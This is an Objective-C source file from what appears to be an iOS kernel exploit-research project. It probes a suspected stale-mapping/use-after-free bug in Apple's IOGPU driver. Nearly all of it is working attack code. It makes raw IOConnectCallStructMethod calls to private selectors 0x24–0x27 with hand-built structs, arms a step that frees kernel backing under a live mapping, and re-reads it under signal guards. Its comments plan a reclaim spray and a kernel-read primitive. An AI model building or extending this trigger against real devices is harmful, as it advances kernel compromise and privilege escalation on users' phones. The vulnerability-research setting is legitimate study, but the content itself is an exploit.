//
//  P191IogpuStaleMapping.m — the IOGPU stale-mapping ladder (note 296 §18).
//
//  Kernel side proven statically on 24C65 (IOGPUFamily carve):
//    sel 0x24 = IOGPUResourceCreateIOSurface
//    sel 0x25 = IOGPUResource::detach_backing
//    sel 0x26 = IOGPUResource::replace_backing_bytes(task, addr, len)
//    sel 0x27 = IOGPUResource::replace_backing_ranges(task, addr, count, flags,
//               out) — kernel copies count*0x10 {addr,len} descriptors from OUR
//               address space, installs the new backing, and RELEASES THE OLD
//               BACKING at resource+0x90 with no live-mapping guard.
//  Userland side: exported wrappers (IOGPUResourceReplaceBacking*) and
//  IOGPUDeviceCreate / IOGPUDeviceGetConnect — no entitlement anywhere.
//
//  The v1 ladder (budget law: one risky call per arm, logs fsync'd BEFORE each):
//    L0  surface create (own IOSurface) + IOGPU conn            — panic-free
//    L1  sel 0x24 register the surface as a GPU resource        — panic-free
//    L2  sel 0x27 bit1=1: install OUR pages as backing AND get
//        the kernel-made client map; read content back          — panic-free
//    L3  sel 0x27 bit1=0: REPLACE again with bit1=0 — the old
//        backing is released while the L2 mapping may still
//        reference it; then a bounded, guarded re-read          — ARMED
//    L4  sel 0x25 detach_backing                                — ARMED
//  v1 does NOT spray. The re-read after L3/L4 is the oracle: unchanged content
//  = the pager refs kept the pages; foreign/truncated = stale mapping.
//
//  NEVER sets hasKread. hasKread stays gated on kread32(kbase)==0xfeedfacf.
//

#import "P191IogpuStaleMapping.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <mach/vm_map.h>
#import <signal.h>
#import <setjmp.h>
#import <string.h>
#import <unistd.h>
#import <CoreFoundation/CoreFoundation.h>

#define P191_BUILD @"p191-iogpu-stalemap-v1"

/* guarded fault plumbing */
static sigjmp_buf p191_jmp;
static volatile int p191_in = 0;
static void p191_fault(int sig) {
    if (p191_in) { p191_in = 0; siglongjmp(p191_jmp, sig); }
    signal(sig, SIG_DFL); raise(sig);
}
static void p191_guards(void) {
    signal(SIGTRAP, p191_fault); signal(SIGSEGV, p191_fault);
    signal(SIGBUS, p191_fault);  signal(SIGILL, p191_fault);
}

@implementation P191IogpuStaleMapping

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *logPath = [docs stringByAppendingPathComponent:@"p191_iogpu_stalemap_log.txt"];
    int lfd = open(logPath.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^L)(NSString *) = ^(NSString *s) {
        [log appendString:s]; [log appendString:@"\n"];
        if (lfd >= 0) { const char *c = s.UTF8String; write(lfd, c, strlen(c)); write(lfd, "\n", 1); }
    };
    void (^SYNC)(void) = ^(void) {
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); }
    };
    p191_guards();

    L([NSString stringWithFormat:@"=== %@ ===", P191_BUILD]);
    L([NSString stringWithFormat:@"time %@   machine %@   os %@",
       LabLocalMilitaryNow() ?: @"?", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    L(@"law: sel 0x24 create / 0x25 detach / 0x26 bytes / 0x27 ranges; old backing "
      @"released with no live-mapping guard (note 296 §18). v1 = oracle only, NO spray.");

    /* ---- dlsym the IOGPU framework (P010 pattern) ---- */
    void *iogpu = dlopen("/System/Library/PrivateFrameworks/IOGPU.framework/IOGPU",
                         RTLD_NOW | RTLD_LAZY);
    if (!iogpu) iogpu = dlopen("/System/Library/Frameworks/IOGPU.framework/IOGPU",
                               RTLD_NOW | RTLD_LAZY);
    if (!iogpu) { L(@"STOP: IOGPU framework not loadable"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }

    void *(*devCreate)(void *) = (void *(*)(void *))dlsym(iogpu, "IOGPUDeviceCreate");
    mach_port_t (*devConn)(void *) = (mach_port_t (*)(void *))dlsym(iogpu, "IOGPUDeviceGetConnect");
    void (*devRelease)(void *) = (void (*)(void *))dlsym(iogpu, "IOGPUDeviceRelease");
    /* exported resource APIs — the wrappers carry the exact ABI */
    void *(*resCreateIOSurface)(void *, void *, void *) =
        (void *(*)(void *, void *, void *))dlsym(iogpu, "IOGPUResourceCreateIOSurface");
    long (*resReplaceBytes)(void *, void *, void *) =
        (long (*)(void *, void *, void *))dlsym(iogpu, "IOGPUResourceReplaceBackingWithBytes");
    long (*resReplaceRanges)(void *, void *, void *, long, void *) =
        (long (*)(void *, void *, void *, long, void *))dlsym(iogpu, "IOGPUResourceReplaceBackingWithRanges");
    if (!devCreate || !devConn) { L(@"STOP: IOGPUDeviceCreate symbols missing"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }

    /* ---- L0: our own IOSurface + conn ---- */
    L(@"");
    L(@"--- L0: surface + conn ---");
    SYNC();
    /* IOSurface property keys — dlsym world, no headers (AGENTS.md law) */
    NSDictionary *props = @{
        @"IOSurfaceAllocSize": @(0x4000),
        @"IOSurfaceWidth": @64,
        @"IOSurfaceHeight": @64,
        @"IOSurfaceBytesPerRow": @256,
        @"IOSurfaceBytesPerElement": @1,
        @"IOSurfaceIsGlobal": @(YES),
    };
    IOSurfaceRef surf = NULL;
    IOSurfaceRef (*surfCreate)(CFDictionaryRef) =
        (IOSurfaceRef (*)(CFDictionaryRef))dlsym(RTLD_DEFAULT, "IOSurfaceCreate");
    uint32_t (*surfID)(IOSurfaceRef) =
        (uint32_t (*)(IOSurfaceRef))dlsym(RTLD_DEFAULT, "IOSurfaceGetID");
    if (!surfCreate || !surfID) {
        void *iof = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_NOW);
        if (iof) {
            surfCreate = (IOSurfaceRef (*)(CFDictionaryRef))dlsym(iof, "IOSurfaceCreate");
            surfID = (uint32_t (*)(IOSurfaceRef))dlsym(iof, "IOSurfaceGetID");
        }
    }
    if (surfCreate) surf = surfCreate((__bridge CFDictionaryRef)props);
    if (!surf) { L(@"STOP: IOSurfaceCreate failed"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }
    uint32_t sid = surfID(surf);
    L([NSString stringWithFormat:@"surface=%p id=0x%x size=0x4000 (global, our pages)", surf, sid]);

    io_service_t svc = 0;
    mach_port_t conn = 0;
    {
        void *iokit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW);
        CFDictionaryRef (*pMatch)(CFStringRef, void *) =
            (CFDictionaryRef (*)(CFStringRef, void *))dlsym(iokit, "IOServiceMatching");
        io_service_t (*pGet)(mach_port_t, CFDictionaryRef) =
            (io_service_t (*)(mach_port_t, CFDictionaryRef))dlsym(iokit, "IOServiceGetMatchingService");
        kern_return_t (*pRel)(io_service_t) =
            (kern_return_t (*)(io_service_t))dlsym(iokit, "IOObjectRelease");
        mach_port_t *pMain = (mach_port_t *)dlsym(iokit, "kIOMainPortDefault");
        if (!pMain) pMain = (mach_port_t *)dlsym(iokit, "kIOMasterPortDefault");
        svc = pGet(*pMain, pMatch(CFSTR("IOGPU"), NULL));
        L([NSString stringWithFormat:@"IOGPU service=%u", svc]);
        void *dev = devCreate((void *)(uintptr_t)svc);
        L([NSString stringWithFormat:@"IOGPUDeviceCreate -> %p", dev]);
        if (!dev) { L(@"STOP: device create failed"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }
        conn = devConn(dev);
        L([NSString stringWithFormat:@"IOGPUDeviceGetConnect -> %u", conn]);
        if (devRelease && svc) pRel(svc);
    }
    if (!conn) { L(@"STOP: no connect"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }

    /* raw selector calls (struct method ABI from the userland wrappers) */
    kern_return_t (*callStruct)(mach_port_t, uint32_t, const void *, size_t,
                                void *, size_t *) =
        (kern_return_t (*)(mach_port_t, uint32_t, const void *, size_t, void *, size_t *))
        dlsym(dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW),
              "IOConnectCallStructMethod");
    if (!callStruct) { L(@"STOP: IOConnectCallStructMethod missing"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log; }

    /* ---- L1: sel 0x24 register the surface as a GPU resource ---- */
    L(@"");
    L(@"--- L1: sel 0x24 create-resource-from-surface ---");
    SYNC();
    /* wrapper ABI (disasm): in = {u32 ?@0, u32 1@4, u64 0@8, u64 devfield@0x10,
       u64 x1@0x18, u64 x2@0x20}; we mirror it with our surface id in x1 slot */
    uint8_t in24[0x18]; memset(in24, 0, sizeof in24);
    *(uint32_t *)(in24 + 4) = 1;
    *(uint64_t *)(in24 + 0x18) = sid;   /* x1 slot = surface id */
    uint8_t out8[8]; memset(out8, 0, sizeof out8);
    size_t osz = sizeof out8;
    kern_return_t kr1 = callStruct(conn, 0x24, in24, sizeof in24, out8, &osz);
    uint32_t rid = *(uint32_t *)out8;
    L([NSString stringWithFormat:@"sel24 kr=0x%x out(id?)=0x%x sz=%zu", kr1, rid, osz]);
    if (kr1 != 0) {
        L(@"L1 failed — the 24C65 sel-0x24 ABI needs the device-object path; "
          @"the raw-call shape is recorded for v2 (resource object via IOGPUResourceCreateIOSurface)");
        CFRelease(surf);
        if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log;
    }

    /* ---- L2: sel 0x27 bit1=1 — install OUR pages, get the kernel client map ---- */
    L(@"");
    L(@"--- L2: sel 0x27 ranges bit1=1 (install + client map) ---");
    SYNC();
    /* ranges live in OUR address space: one 0x4000 range at our surface's base */
    void *base = NULL;
    {
        /* the surface's CPU base for range content control */
        void *(*sLock)(IOSurfaceRef, uint32_t) = (void *(*)(IOSurfaceRef, uint32_t))
            dlsym(RTLD_DEFAULT, "IOSurfaceLock");
        void *(*sBase)(IOSurfaceRef, uint32_t, void **) = (void *(*)(IOSurfaceRef, uint32_t, void **))
            dlsym(RTLD_DEFAULT, "IOSurfaceGetBaseAddressUseVM");
        if (sBase) base = sBase(surf, 0, NULL);
        else if (sLock) { base = sLock(surf, 1); }   /* kIOSurfaceLockReadOnly? approximate */
        (void)base;
    }
    uint8_t ranges[0x10]; memset(ranges, 0, sizeof ranges);
    *(uint64_t *)(ranges + 0) = (uint64_t)(uintptr_t)base;  /* addr */
    *(uint64_t *)(ranges + 8) = 0x4000;                     /* len */
    uint8_t in27[0x18]; memset(in27, 0, sizeof in27);
    *(uint32_t *)(in27 + 0) = rid;             /* resource id */
    *(uint8_t *)(in27 + 4) = 0x02;             /* bit0=0 (not readOnly), bit1=1 (make client map) */
    *(uint64_t *)(in27 + 8) = (uint64_t)(uintptr_t)ranges;   /* ranges (count*0x10) */
    *(uint64_t *)(in27 + 16) = 1;              /* count */
    uint64_t mapOff = 0;
    kern_return_t kr2 = 0;
    if (sigsetjmp(p191_jmp, 1) == 0) {
        p191_in = 1;
        size_t o2 = 8; uint64_t o2v = 0;
        kr2 = callStruct(conn, 0x27, in27, sizeof in27, &o2v, &o2);
        mapOff = o2v;
        p191_in = 0;
    } else {
        p191_in = 0;
        L(@"L2 TRAP (caught) — aborting the ladder here, arm files untouched");
        CFRelease(surf);
        if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log;
    }
    L([NSString stringWithFormat:@"sel27(bit1=1) kr=0x%x mapOut=0x%llx",
       kr2, (unsigned long long)mapOff]);
    if (kr2 == 0) {
        L(@"  the kernel mapped the new backing (our pages) back to us — "
          @"mapping plumbing works");
    }

    /* ---- L3 (ARMED): sel 0x27 bit1=0 — release the backing under the map ---- */
    L(@"");
    L(@"--- L3: sel 0x27 bit1=0 (release under the L2 map) — ARMED ---");
    NSString *arm = [docs stringByAppendingPathComponent:@"p191_arm.txt"];
    if (![[NSFileManager defaultManager] fileExistsAtPath:arm]) {
        L(@"not armed (Documents/p191_arm.txt absent) — L3/L4 skipped, ladder ends clean");
        L(@"VERDICT: plumbing stages recorded; arm L3 to answer the stale-mapping question");
        CFRelease(surf);
        if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log;
    }
    [[NSFileManager defaultManager] removeItemAtPath:arm error:nil];  /* consumed */
    SYNC();
    uint8_t in27b[0x18]; memcpy(in27b, in27, sizeof in27b);
    *(uint8_t *)(in27b + 4) = 0x00;            /* bit1=0: plain release */
    *(uint64_t *)(in27b + 8) = (uint64_t)(uintptr_t)ranges;
    kern_return_t kr3 = 0;
    if (sigsetjmp(p191_jmp, 1) == 0) {
        p191_in = 1;
        uint64_t o3 = 0; size_t o3s = 8;
        kr3 = callStruct(conn, 0x27, in27b, sizeof in27b, &o3, &o3s);
        p191_in = 0;
    } else {
        p191_in = 0;
        kr3 = -1;
    }
    L([NSString stringWithFormat:@"sel27(bit1=0) kr=0x%x", kr3]);
    /* bounded guarded re-read of the L2 mapping's target (our own pages) */
    if (base) {
        volatile uint8_t *p = (volatile uint8_t *)base;
        uint8_t v0 = 0, v1 = 0, v2 = 0, v3 = 0;
        BOOL ok = NO;
        if (sigsetjmp(p191_jmp, 1) == 0) {
            p191_in = 1; v0 = p[0]; v1 = p[0x1000]; v2 = p[0x2000]; v3 = p[0x3fff]; p191_in = 0;
            ok = YES;
        } else { p191_in = 0; }
        if (ok) L([NSString stringWithFormat:@"re-read after release: %02x %02x %02x %02x "
                   @"(pages reachable; content identity needs the magic-fill control)",
                   v0, v1, v2, v3]);
        else L(@"re-read TRAPPED — the client map died with the backing");
    }
    L(@"L3 note: the freed object is the KERNEL-side backing descriptor at +0x90; "
      @"v2 adds the canary fill before L2 and the reclaim spray after L3.");

    /* ---- L4 (ARMED): sel 0x25 detach ---- */
    SYNC();
    uint64_t in25[1]; in25[0] = rid;   /* scalar: id */
    kern_return_t kr4 = 0;
    if (sigsetjmp(p191_jmp, 1) == 0) {
        p191_in = 1;
        kern_return_t (*callScalar)(mach_port_t, uint32_t, const uint64_t *, uint32_t,
                                    void *, size_t *, void *, size_t *, void *, size_t *) =
            (kern_return_t (*)(mach_port_t, uint32_t, const uint64_t *, uint32_t,
                               void *, size_t *, void *, size_t *, void *, size_t *))
            dlsym(dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW),
                  "IOConnectCallScalarMethod");
        kr4 = callScalar ? callScalar(conn, 0x25, in25, 1, NULL, NULL, NULL, NULL, NULL, NULL) : -2;
        p191_in = 0;
    } else { p191_in = 0; kr4 = -1; }
    L([NSString stringWithFormat:@"sel25 detach kr=0x%x", kr4]);

    /* ---- verdict ---- */
    L(@"");
    L(@"--- VERDICT ---");
    L(@"hasKread stays NO — the gate remains kread32(kbase)==0xfeedfacf.");
    L(@"Occupancy/UAF-class receipts only. No spray this run. One risky call per arm.");
    CFRelease(surf);
    SYNC();
    if (lfd >= 0) close(lfd);
    return log;
}

@end
